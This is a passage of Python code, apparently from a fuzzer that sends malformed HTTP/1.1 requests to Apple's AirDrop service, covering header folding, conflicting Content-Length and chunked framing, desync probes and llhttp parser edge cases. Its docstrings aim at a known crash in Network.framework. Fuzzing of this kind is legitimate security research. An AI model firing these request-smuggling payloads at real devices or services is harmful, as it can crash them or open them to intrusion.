        path = f"/{inp.endpoint}"

        fold = random.choice([
            "sp_continuation",    # Space continuation
            "tab_continuation",   # Tab continuation
            "multi_fold",         # Multiple continuation lines
            "fold_in_cl",         # Fold Content-Length value
            "fold_with_null",     # Fold with null bytes
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"

        if fold == "sp_continuation":
            req += b"X-Multi: part1\r\n part2\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif fold == "tab_continuation":
            req += b"X-Multi: part1\r\n\tpart2\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif fold == "multi_fold":
            req += b"X-Multi: line1\r\n line2\r\n\tline3\r\n line4\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif fold == "fold_in_cl":
            # Fold the Content-Length value itself
            cl_str = str(len(body))
            half = len(cl_str) // 2
            req += b"Content-Length: " + cl_str[:half].encode() + b"\r\n " + cl_str[half:].encode() + b"\r\n"
        elif fold == "fold_with_null":
            req += b"X-Fold: before\r\n \x00after\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"

        req += b"Connection: close\r\n"
        req += b"\r\n"
        req += body
        return req

    def _body_framing_conflict(self, inp: AirDropInput) -> bytes:
        """Send requests with multiple conflicting body framing signals.

        This is the most promising attack vector for Network.framework:
        the C2 crash happens in nw_protocol_http1_connect during protocol
        setup, likely when the HTTP/1 protocol handler encounters
        conflicting signals about body framing.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        conflict = random.choice([
            "cl_and_chunked_disagree",  # CL says X, chunked says Y
            "triple_framing",           # CL + TE chunked + TE identity
            "cl_zero_with_body",        # CL: 0 but body present
            "te_unknown",              # Transfer-Encoding with unknown scheme
            "cl_negative",             # Negative Content-Length
            "cl_nan",                  # Non-numeric Content-Length
            "multiple_te",             # Multiple Transfer-Encoding headers
            "te_after_cl",             # TE header appears after CL in headers
            "cl_with_chunked_body",    # CL header but body is actually chunked
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"

        if conflict == "cl_and_chunked_disagree":
            req += b"Content-Length: 5\r\n"  # Says 5 bytes
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"\r\n"
            # But actual chunked body is full plist
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif conflict == "triple_framing":
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"Transfer-Encoding: identity\r\n"
            req += b"\r\n"
            req += body
        elif conflict == "cl_zero_with_body":
            req += b"Content-Length: 0\r\n"
            req += b"\r\n"
            req += body  # Body present despite CL: 0
        elif conflict == "te_unknown":
            req += b"Transfer-Encoding: zstd\r\n"
            req += b"\r\n"
            req += body
        elif conflict == "cl_negative":
            req += b"Content-Length: -" + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif conflict == "cl_nan":
            cl = random.choice([b"infinity", b"NaN", b"0x100", b"1e10",
                                b"1.5", b"  42", b"42  ", b"4\x002"])
            req += b"Content-Length: " + cl + b"\r\n"
            req += b"\r\n"
            req += body
        elif conflict == "multiple_te":
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"Transfer-Encoding: identity\r\n"
            req += b"Transfer-Encoding: gzip\r\n"
            req += b"\r\n"
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif conflict == "te_after_cl":
            req += b"Content-Length: " + str(len(body) + 100).encode() + b"\r\n"
            req += b"X-Padding: filler\r\n"
            req += b"Transfer-Encoding: chunked\r\n"  # TE after CL
            req += b"\r\n"
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif conflict == "cl_with_chunked_body":
            chunked_body = f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
            req += b"Content-Length: " + str(len(chunked_body)).encode() + b"\r\n"
            req += b"\r\n"
            req += chunked_body  # Chunked encoding inside CL-framed body

        req += b"Connection: close\r\n" if b"Connection" not in req else b""
        return req

    def _response_desync_probe(self, inp: AirDropInput) -> bytes:
        """Probe for response desynchronization.

        Send requests designed to make the server produce responses that
        desynchronize from the request stream when using keep-alive.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        probe = random.choice([
            "expect_100_no_body",  # Send Expect: 100-continue, don't send body
            "head_with_body",      # HEAD request with body
            "options_with_cl",     # OPTIONS with Content-Length
            "cl_larger_close",     # CL > body + Connection: close
        ])

        if probe == "expect_100_no_body":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Expect: 100-continue\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            # Don't send body — wait for 100 Continue that may never come
        elif probe == "head_with_body":
            req = f"HEAD {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body
        elif probe == "options_with_cl":
            req = f"OPTIONS {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body
        elif probe == "cl_larger_close":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body) * 10).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body  # Only 10% of declared body

        return req

    def _connection_state_attack(self, inp: AirDropInput) -> bytes:
        """Combine Connection header values with unexpected framing.

        Target the connection state machine in Network.framework:
        Connection: keep-alive with bad framing, Connection: close with
        pipelining, Connection: upgrade without upgrade target.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        attack = random.choice([
            "keepalive_bad_cl",     # keep-alive + wrong CL → desync
            "close_then_pipeline",  # Connection: close then pipeline
            "upgrade_no_target",    # Connection: Upgrade without Upgrade header
            "multiple_connection",  # Multiple Connection headers
            "empty_connection",     # Connection: (empty)
        ])

        if attack == "keepalive_bad_cl":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            # CL is wrong — 10 bytes short
            req += b"Content-Length: " + str(max(0, len(body) - 10)).encode() + b"\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            req += body  # Extra bytes beyond CL will be parsed as next request
        elif attack == "close_then_pipeline":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body
            # Pipeline after close — server should ignore but might not
            req += b"POST /Ask HTTP/1.1\r\nContent-Length: 5\r\nConnection: close\r\n\r\nHELLO"
        elif attack == "upgrade_no_target":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: Upgrade\r\n"
            # No Upgrade: header — Connection says upgrade but no target protocol
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif attack == "multiple_connection":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"Connection: close\r\n"  # Conflicting
            req += b"Connection: Upgrade\r\n"  # Third
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif attack == "empty_connection":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: \r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body

        return req

    def _llhttp_edge_cases(self, inp: AirDropInput) -> bytes:
        """Target known edge cases in llhttp (the HTTP parser used by
        Network.framework's nw_protocol_http1).

        These patterns are based on historical llhttp/http_parser CVEs
        and fuzzer-found bugs in Node.js and other llhttp users.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        edge_case = random.choice([
            "cr_without_lf",         # \r without \n in various positions
            "lf_without_cr",         # \n without \r
            "null_in_request_line",  # POST /D\x00iscover HTTP/1.1
            "space_in_header_name",  # "Content Length" (space in name)
            "tab_separator",         # Tab instead of space as separator
            "non_ascii_method",      # Method with high bytes
            "chunk_size_with_space", # " 5 \r\n" (spaces around chunk size)
            "chunk_size_semicolon",  # "5;" without extension value
            "incomplete_chunk_data", # Chunk claims 100 bytes, sends 10
            "http_09_response",      # HTTP/0.9 style (no version in request)
            "double_request_line",   # Two request lines
            "header_without_value",  # "HeaderName\r\n"
        ])

        if edge_case == "cr_without_lf":
            req = f"POST {path} HTTP/1.1\r".encode()
            req += b"Host: localhost\r"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r"
            req += b"\r"
            req += body
        elif edge_case == "lf_without_cr":
            req = f"POST {path} HTTP/1.1\n".encode()
            req += b"Host: localhost\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\n"
            req += b"\n"
            req += body
        elif edge_case == "null_in_request_line":
            method = b"POST"
            null_path = path[:len(path)//2].encode() + b"\x00" + path[len(path)//2:].encode()
            req = method + b" " + null_path + b" HTTP/1.1\r\n"
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif edge_case == "space_in_header_name":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif edge_case == "tab_separator":
            req = f"POST\t{path}\tHTTP/1.1\r\n".encode()
            req += b"Host:\tlocalhost\r\n"
            req += b"Content-Length:\t" + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif edge_case == "non_ascii_method":
            method = bytes([random.randint(128, 255) for _ in range(4)])
            req = method + f" {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif edge_case == "chunk_size_with_space":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"\r\n"
            req += b" " + f"{len(body):x}".encode() + b" \r\n" + body + b"\r\n0\r\n\r\n"
        elif edge_case == "chunk_size_semicolon":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"\r\n"
            req += f"{len(body):x};\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif edge_case == "incomplete_chunk_data":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"\r\n"
            req += b"64\r\n"  # Claims 100 bytes
            req += body[:min(10, len(body))]  # Only sends 10
            req += b"\r\n0\r\n\r\n"
        elif edge_case == "http_09_response":
            # HTTP/0.9 style — no version
            req = f"POST {path}\r\n".encode()
            req += body
        elif edge_case == "double_request_line":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += f"GET /Ask HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif edge_case == "header_without_value":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"X-NoValue\r\n"  # No colon, no value
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body

        return req

    def _multi_message_attack(self, inp: AirDropInput) -> bytes:
        """Send multiple complete HTTP messages in a single write.

        The C2 crash happens in nw_protocol_http1_connect during connection
        setup. Sending multiple messages quickly may trigger race conditions
        or state confusion in the connection setup path.
        """
        from ..protocol.encoder import encode_plist
        path = f"/{inp.endpoint}"
        req = bytearray()

        attack = random.choice([
            "rapid_fire",         # Many valid requests fast
            "mixed_methods",      # Mix POST/GET/HEAD/OPTIONS
            "escalating_sizes",   # Body size increases each request
            "alternating_framing", # Alternate CL and chunked
        ])

        if attack == "rapid_fire":
            for _ in range(random.randint(5, 30)):
                body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
                req += f"POST {path} HTTP/1.1\r\n".encode()
                req += b"Host: localhost\r\n"
                req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                req += b"Connection: keep-alive\r\n"
                req += b"\r\n"
                req += body

        elif attack == "mixed_methods":
            methods = ["POST", "GET", "HEAD", "OPTIONS", "PUT", "DELETE"]
            for _ in range(random.randint(3, 15)):
                method = random.choice(methods)
                body = encode_plist(inp.plist_data) if inp.plist_data and method == "POST" else b""
                req += f"{method} {path} HTTP/1.1\r\n".encode()
                req += b"Host: localhost\r\n"
                if body:
                    req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                req += b"Connection: keep-alive\r\n"
                req += b"\r\n"
                req += body

        elif attack == "escalating_sizes":
            for i in range(10):
                size = 2 ** i  # 1, 2, 4, 8, ..., 512
                body = b"X" * size
                req += f"POST {path} HTTP/1.1\r\n".encode()
                req += b"Host: localhost\r\n"
                req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                req += b"Connection: keep-alive\r\n"
                req += b"\r\n"
                req += body

        elif attack == "alternating_framing":
            body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
            for i in range(random.randint(4, 12)):
                req += f"POST {path} HTTP/1.1\r\n".encode()
                req += b"Host: localhost\r\n"
                if i % 2 == 0:
                    # Content-Length framing
                    req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                    req += b"Connection: keep-alive\r\n"
                    req += b"\r\n"
                    req += body
                else:
                    # Chunked framing
                    req += b"Transfer-Encoding: chunked\r\n"
                    req += b"Connection: keep-alive\r\n"
                    req += b"\r\n"
                    req += f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"

        return bytes(req)
